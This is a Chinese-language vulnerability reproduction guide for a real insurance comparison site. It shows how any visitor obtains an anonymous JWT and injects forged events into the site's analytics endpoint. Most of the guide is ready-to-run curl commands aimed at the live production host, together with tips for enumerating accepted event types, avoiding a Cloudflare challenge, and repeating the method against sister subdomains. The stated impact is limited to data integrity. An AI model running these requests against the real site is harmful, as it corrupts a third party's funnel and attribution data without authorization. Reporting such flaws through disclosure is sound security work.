# car-insurance 系保险比价站 /api/formEvent 匿名 JWT 遥测事件注入

## 结论
`PUT /api/formEvent` 的鉴权仅到"匿名 JWT 有效性"这一层：`session.uuid` 是 `GET /form?vertical_alias=car-insurance` 免费下发的 HS256 JWT（payload 只有 `uuid` / `iat`，**无 exp、无需注册**）。服务端**不校验**事件来源、不校验 `page` / `metadata` 归属，只要 `event_type` 落在枚举内就照单全收并回显 ingest 计数。

安全影响（如实边界）：
- 任意未注册访客可向车险报价漏斗的遥测/分析管道注入任意事件与页面标识；
- 后果是**数据完整性**受损：漏斗转化率、A/B 实验分组、投放归因指标可被污染；
- **不可读**（无查询/回读接口）、**不写业务库**、不触碰 PII、不能提权 → 严重度 low。

## 前置条件
1. 目标为 EverQuote/Ocelot 系保险比价前端：响应头 `x-opennext` / `x-cache: ...cloudfront`，或前端 bundle 出现 `ocelot.services.everquote.com`；`/form` 与 `/api/formEvent` 同源。
2. 公网可达、无需账号。
3. 本机有系统代理时必须 `--noproxy '*'`，否则流量被拉回 Cloudflare 挑战（403 + `cf-mitigated: challenge`），会被误判成漏洞不存在。

## 复现步骤

### ① 免费取得匿名身份
```bash
curl -sS --noproxy '*' -D - -o /dev/null \
  "https://car-insurance.money.com/form?vertical_alias=car-insurance"
```
期望：`HTTP/1.1 200 OK` + `Set-Cookie: session.uuid=eyJ...; Path=/; Max-Age=86400; Secure`
JWT 为 HS256，解出来 payload 只有 `{"uuid": "...", "iat": ...}`，**没有 exp**。
```bash
JWT='eyJ...'
```

### ② 注入伪造事件
```bash
curl -sS --noproxy '*' -X PUT "https://car-insurance.money.com/api/formEvent" \
  -H 'Content-Type: application/json' \
  -H "session.uuid: $JWT" \
  -H "Cookie: session.uuid=$JWT" \
  --data-binary '[{"event_type":"page_loaded","page":"probe-20668","timestamp":"2026-11-12T00:00:00.000Z","metadata":{"probe":"20668"}}]'
```
期望：
```http
HTTP/1.1 200 OK
{"message":"Events ingested","count":1}
```
`page` / `metadata` 由客户端完全控制，服务端不做白名单/归属校验。

### ③ 阴性对照（证明门是匿名 JWT，不是业务身份）
同一条 body，**去掉** `session.uuid` header 与 Cookie：
```bash
curl -sS --noproxy '*' -X PUT "https://car-insurance.money.com/api/formEvent" \
  -H 'Content-Type: application/json' \
  --data-binary '[{"event_type":"page_loaded","page":"probe-20668","timestamp":"2026-11-12T00:00:00.000Z","metadata":{"probe":"20668"}}]'
```
期望：`HTTP/1.1 401 Unauthorized` + `{"message":"Unauthorized"}`

### ④ 枚举边界确认
`event_type` 不在枚举内 → `400`。可用枚举约 24 个值，实测包含：
`page_loaded`、`element_clicked`、`dropped_lead_outcome`、`fenris_data`、`marketing_services_eligibility` 等。
先发 `page_loaded` 建基准，再逐个换值探测枚举边界。

## 判据
三条同时成立才记成立：
1. 带 JWT → 200 且 `count` 与发送条数一致；
2. 不带 JWT → 401（阴性对照，排除"接口本来就公开"）；
3. 枚举外 `event_type` → 400（证明存在结构校验，但 `page`/`metadata` 无校验）。

## 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 401 | JWT 缺失 / 跨域复用别的站签的 JWT | 回到 ① 在本站重新取 |
| 400 | `event_type` 拼错或不在枚举内 | 先发 `page_loaded` |
| 403 + `cf-mitigated: challenge` | 本机系统代理把流量拉回 Cloudflare | 加 `--noproxy '*'` 直连 |
| 200 但 `count: 0` | 事件被静默丢弃 | 检查 `timestamp` 为 ISO8601 带 `Z`；body 必须是**数组** |

## 横向复用
同族 `*.money.com` 保险子站（如 `home-insurance`）同源同机理：把 Host 换掉，用
`GET /form?vertical_alias=<vertical>` 先探该站是否同样签发匿名 JWT，再重跑 ②③。
注意本条**只写不读**，不要误解为"能导出用户数据"。
